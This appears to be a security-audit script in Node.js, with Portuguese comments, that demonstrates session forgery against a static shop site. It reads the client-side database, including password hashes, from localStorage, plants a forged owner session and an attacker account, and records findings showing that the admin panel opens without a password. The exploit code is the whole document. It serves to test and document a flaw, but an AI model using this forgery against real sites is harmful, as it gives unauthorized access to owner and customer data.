'use strict';
/* ATAQUE 01 — Forja de sessão: qualquer visitante pode tornar-se a dona da loja.
   Hipótese: a "sessão" é só {userId, role} em localStorage, sem assinatura nem
   verificação no servidor. Basta escrever userId de uma conta existente. */
const fs = require('fs');
const path = require('path');
const { loadPage, SITE } = require('../tools/harness.js');

const OUT = path.resolve(__dirname, '..', 'evidence');
fs.mkdirSync(OUT, { recursive: true });

(async () => {
  const result = { attack: 'session-forgery', findings: [] };

  // 0. Sonda: o site semeia a própria base de dados no primeiro carregamento.
  const probe = await loadPage('index.html');
  const db = JSON.parse(probe.win.localStorage.getItem('kikaus.db.v2'));
  const owner = db.users.find(u => u.role === 'dona');
  result.targetAccount = { email: owner.email, id: owner.id };
  result.findings.push({
    id: 'F1.1',
    title: 'Base de dados inteira legível no localStorage',
    detail: `Um visitante sem sessão lê ${db.users.length} contas, ${db.orders.length} encomendas e ${db.products.length} produtos, incluindo hashes de palavra-passe, diretamente em localStorage['kikaus.db.v2'].`,
    evidence: { dbKey: 'kikaus.db.v2', users: db.users.length, orders: db.orders.length, products: db.products.length }
  });

  // 1. Sem sequer passar pelo formulário: injetar a sessão da dona.
  const forgedSession = JSON.stringify({ userId: owner.id, role: 'dona', since: Date.now() });
  const seeded = { 'kikaus.db.v2': JSON.stringify(db), 'kikaus.session.v2': forgedSession };
  const { win, doc } = await loadPage('admin.html', seeded);

  const gateHidden = doc.getElementById('admin-gate') ? doc.getElementById('admin-gate').hidden : null;
  const app = doc.getElementById('admin-app');
  const appHidden = app ? app.hidden : null;
  const h1 = app ? app.querySelector('h1') : null;
  result.gateHidden = gateHidden;
  result.panelVisible = appHidden === false;
  result.panelHeading = h1 ? h1.textContent.trim() : null;
  result.statsVisible = app ? app.querySelector('.kpi-value') !== null : false;

  result.findings.push({
    id: 'F1.2',
    title: 'Sessão forjada abre o painel da dona sem palavra-passe',
    detail: 'Definir localStorage["kikaus.session.v2"] = {"userId":"u-owner","role":"dona"} e abrir admin.html revela o painel completo: receita, lucro, encomendas e dados de clientes. Nenhuma palavra-passe foi usada.',
    evidence: {
      sessionKey: 'kikaus.session.v2',
      forgedValue: forgedSession,
      gateHidden,
      panelVisible: result.panelVisible,
      panelHeading: result.panelHeading
    }
  });

  // 2. A "role" dentro da sessão é irrelevante — o site confia no registo da BD.
  //    (prova extra: bastou o userId; se o atacante alterar db.users pode ainda declarar-se dona)
  const escalated = JSON.parse(JSON.stringify(db));
  escalated.users.push({ id: 'u-evil', name: 'Atacante', email: 'evil@example.test', password: 'x', role: 'dona', createdAt: '2026-01-01' });
  const seeded2 = { 'kikaus.db.v2': JSON.stringify(escalated), 'kikaus.session.v2': JSON.stringify({ userId: 'u-evil', role: 'dona' }) };
  const second = await loadPage('admin.html', seeded2);
  result.attackerAccountPanel = second.doc.getElementById('admin-app') && !second.doc.getElementById('admin-app').hidden;
  result.attackerPanelHeading = second.doc.querySelector('#admin-app h1') ? second.doc.querySelector('#admin-app h1').textContent.trim() : null;

  result.findings.push({
    id: 'F1.3',
    title: 'Conta criada pelo atacante com role "dona" entra no painel',
    detail: 'A autorização é decidida por um campo role gravado no navegador. Inserir um utilizador próprio com role:"dona" na BD local e apontar a sessão para o seu id abre o painel.',
    evidence: { attackerPanelVisible: result.attackerAccountPanel, heading: result.attackerPanelHeading }
  });

  // 3. Nota de modelo de ameaça: o controlo de acesso não é verificável — não existe servidor.
  result.modelNote = 'Como todos os dados e todas as verificações vivem no cliente, qualquer controlo de acesso pode ser contornado pelo próprio visitante (DevTools/consola). Num alojamento estático isto não é "invasão" no sentido clássico, mas significa que o painel só é privado enquanto ninguém souber abrir o inspetor.';

  fs.writeFileSync(path.join(OUT, '01-session-forgery.json'), JSON.stringify(result, null, 2));
  console.log(JSON.stringify(result, null, 2));
})();
